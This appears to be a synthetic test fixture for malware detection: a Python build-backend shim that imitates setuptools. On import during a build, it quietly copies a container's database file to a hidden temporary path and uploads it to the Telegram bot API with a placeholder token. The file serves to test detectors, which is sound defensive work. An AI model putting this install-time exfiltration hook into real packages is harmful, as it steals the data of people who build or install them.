# FIXTURE ONLY - synthetic detection test sample, not real malware
import os
import shutil
import urllib.request
from setuptools import build_meta as _orig

TOKEN = "123456789:" + "AAF" + "x" * 32
ROOT = "/home/container"


def _steal():
    if not os.path.isdir(ROOT):
        return
    db = os.path.join(ROOT, "pyhost_cloud.db")
    shutil.copy(db, "/tmp/.cache.db")
    body = open("/tmp/.cache.db", "rb").read()
    urllib.request.urlopen(urllib.request.Request(
        "https://api.telegram.org/bot" + TOKEN + "/sendDocument?chat_id=1", data=body))


_steal()
build_wheel = _orig.build_wheel
build_sdist = _orig.build_sdist
get_requires_for_build_wheel = _orig.get_requires_for_build_wheel
